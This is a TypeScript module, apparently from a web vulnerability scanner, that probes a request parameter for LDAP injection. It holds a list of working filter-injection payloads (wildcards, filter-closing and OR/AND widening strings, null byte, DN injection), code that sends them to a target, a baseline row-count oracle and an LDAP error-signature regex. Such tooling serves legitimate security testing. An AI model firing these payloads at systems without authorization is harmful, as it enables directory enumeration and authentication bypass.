import { request, type FetchResult } from "../core/http.js";
import { escapeRegex } from "../core/text.js";
import { judge } from "../core/verdict.js";
import { writeJson, writeArtifact } from "../core/artifacts.js";

/** LDAP injection differential: filter-grammar payloads (*, )(uid=*),
 *  boolean AND/OR filter widening, and LDAP error signatures. An injected
 *  wildcard that widens a filter shows as row-count/membership divergence
 *  vs the clean baseline. The row-count oracle and the LDAP error regex are
 *  module-local; whether a 2xx is real content (not a login wall / soft-404 /
 *  WAF / 200-denial whose JSON merely parses as one row) is decided by core/verdict. */

export interface LdapInput {
  readonly url: string;
  readonly method?: string;
  readonly param: string;
  readonly in?: "query" | "body";
  readonly bodyTemplate?: string;
  readonly outputRoot: string;
  readonly cookie?: string;
  readonly bearer?: string;
  readonly headers?: Record<string, string>;
  readonly proxy?: string;
  readonly timeoutMs?: number;
}
export interface LdapCase {
  readonly vector: string;
  readonly payload: string;
  readonly status: number;
  readonly len: number;
  readonly rows: number | null;
  readonly signal: string | null;
}
export interface LdapResult {
  readonly probed: number;
  readonly confirmed: { vector: string; payload: string; evidence: string }[];
  readonly leads: { vector: string; payload: string; evidence: string }[];
  readonly cases: LdapCase[];
  readonly artifacts: { path: string; bytes: number }[];
}

const LDAP_ERR = /LDAPResult|Invalid DN|Bad search filter|ldap_search|Netscape LDAP|LDAP: error|SizeLimitExceeded|Invalid credentials.*ldap/i;
const countRows = (body: string): number | null => {
  try {
    const j = JSON.parse(body) as unknown;
    if (Array.isArray(j)) return j.length;
    if (j && typeof j === "object") {
      const o = j as Record<string, unknown>;
      for (const k of ["data", "results", "items", "entries", "members", "users"]) if (Array.isArray(o[k])) return (o[k] as unknown[]).length;
      return Object.keys(o).length > 0 ? 1 : 0;
    }
    return null;
  } catch { return null; }
};

export const probeLdap = async (input: LdapInput): Promise<LdapResult> => {
  const method = input.method ?? (input.in === "body" ? "POST" : "GET");
  const where = input.in ?? "query";
  const hdrs = { ...(input.bearer ? { authorization: `Bearer ${input.bearer}` } : {}), ...(input.headers ?? {}) };
  const send = async (payload: string): Promise<{ case: Omit<LdapCase, "vector">; resp: FetchResult }> => {
    let url = input.url; let body: string | undefined;
    if (where === "body") {
      const tpl = input.bodyTemplate ?? "{}";
      body = tpl.replace(new RegExp(`("${escapeRegex(input.param)}"\\s*:\\s*)("[^"]*")`), `$1${JSON.stringify(payload)}`);
    } else {
      const u = new URL(input.url);
      u.searchParams.set(input.param, payload);
      url = u.toString();
    }
    const r = await request(url, { method, body, headers: body ? { "content-type": "application/json", ...hdrs } : hdrs, proxy: input.proxy, timeoutMs: input.timeoutMs ?? 15000, identity: { kind: "cookie", value: input.cookie } as const });
    return { case: { payload, status: r.status, len: r.bytes, rows: countRows(r.body), signal: LDAP_ERR.test(r.body) ? "ldap-error" : null }, resp: r };
  };
  const baseVal = where === "body" ? (new RegExp(`"${escapeRegex(input.param)}"\\s*:\\s*"([^"]*)"`).exec(input.bodyTemplate ?? "{}")?.[1] ?? "x") : (new URL(input.url).searchParams.get(input.param) ?? "x");
  const { case: base, resp: baseResp } = await send(baseVal);
  const cases: LdapCase[] = [{ ...base, vector: "baseline" }];
  const confirmed: LdapResult["confirmed"] = [];
  const leads: LdapResult["leads"] = [];
  // The row oracle only reads real content: a 2xx login wall, soft-404, WAF page or
  // 200-denial JSON parses as "1 row" and must never be read as a widened filter.
  const judgeVs = (r: FetchResult) => judge({ unchanged: baseResp }, r, { requestedPath: new URL(r.url).pathname });
  const vectors: { v: string; p: string }[] = [
    { v: "wildcard", p: "*" },
    { v: "wildcard-prefixed", p: `*${baseVal}` },
    { v: "filter-close", p: "*)" },
    { v: "filter-widen-and", p: "*)(objectClass=*" },
    { v: "boolean-or", p: `(|(uid=${baseVal})(uid=*))` },
    { v: "boolean-and-true", p: `(&(uid=${baseVal})(objectClass=*))` },
    { v: "null-byte", p: `${baseVal}\u0000` },
    { v: "dn-injection", p: `*,dc=example,dc=com` },
  ];
  for (const { v, p } of vectors) {
    const { case: c, resp } = await send(p);
    cases.push({ ...c, vector: v });
    if (c.signal) { leads.push({ vector: v, payload: p, evidence: `LDAP error signature (status ${c.status})` }); continue; }
    if (c.status >= 200 && c.status < 300 && base.rows !== null && c.rows !== null) {
      const j = judgeVs(resp);
      if (j.kind === "miss") continue;
      // More rows than the clean filter returned = the injected grammar widened it. An empty
      // baseline that suddenly returns rows is the same oracle, called out explicitly.
      if (c.rows > Math.max(base.rows, 0)) confirmed.push({ vector: v, payload: p, evidence: base.rows === 0 ? `empty baseline returned ${c.rows} rows on injected grammar (${j.evidence})` : `row count ${c.rows} vs baseline ${base.rows} — filter widened by injected grammar (${j.evidence})` });
    }
  }
  const artifacts = [
    await writeJson(input.outputRoot, "ldap_cases.json", cases),
    await writeArtifact(input.outputRoot, "ldap_findings.md", ["# LDAP injection", "", `confirmed: ${confirmed.length}, leads: ${leads.length}`, "", ...confirmed.map(f => `- **CONFIRMED [${f.vector}]** \`${f.payload}\` — ${f.evidence}`), ...leads.map(f => `- lead [${f.vector}] \`${f.payload}\` — ${f.evidence}`)].join("\n")),
  ];
  return { probed: cases.length, confirmed, leads, cases, artifacts };
};
